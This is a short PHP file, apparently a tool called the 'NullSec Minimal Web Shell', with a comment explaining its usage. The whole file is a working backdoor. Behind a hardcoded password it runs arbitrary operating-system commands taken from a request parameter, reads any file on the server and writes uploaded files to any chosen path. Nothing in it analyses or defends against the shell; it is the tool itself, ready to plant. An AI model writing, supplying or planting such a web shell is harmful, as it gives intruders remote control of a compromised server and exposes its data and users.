<?php
/*
 * NullSec Minimal Web Shell
 * Usage: ?c=command or ?f=file_to_read
 * Password protected: ?p=nullsec&c=command
 */

$p='nullsec';
if(isset($_REQUEST['p'])&&$_REQUEST['p']===$p){
    if(isset($_REQUEST['c'])){
        echo '<pre>'.shell_exec($_REQUEST['c']).'</pre>';
    }
    if(isset($_REQUEST['f'])){
        echo '<pre>'.htmlspecialchars(file_get_contents($_REQUEST['f'])).'</pre>';
    }
    if(isset($_REQUEST['u'])&&isset($_FILES['x'])){
        move_uploaded_file($_FILES['x']['tmp_name'],$_REQUEST['u']);
    }
}
?>
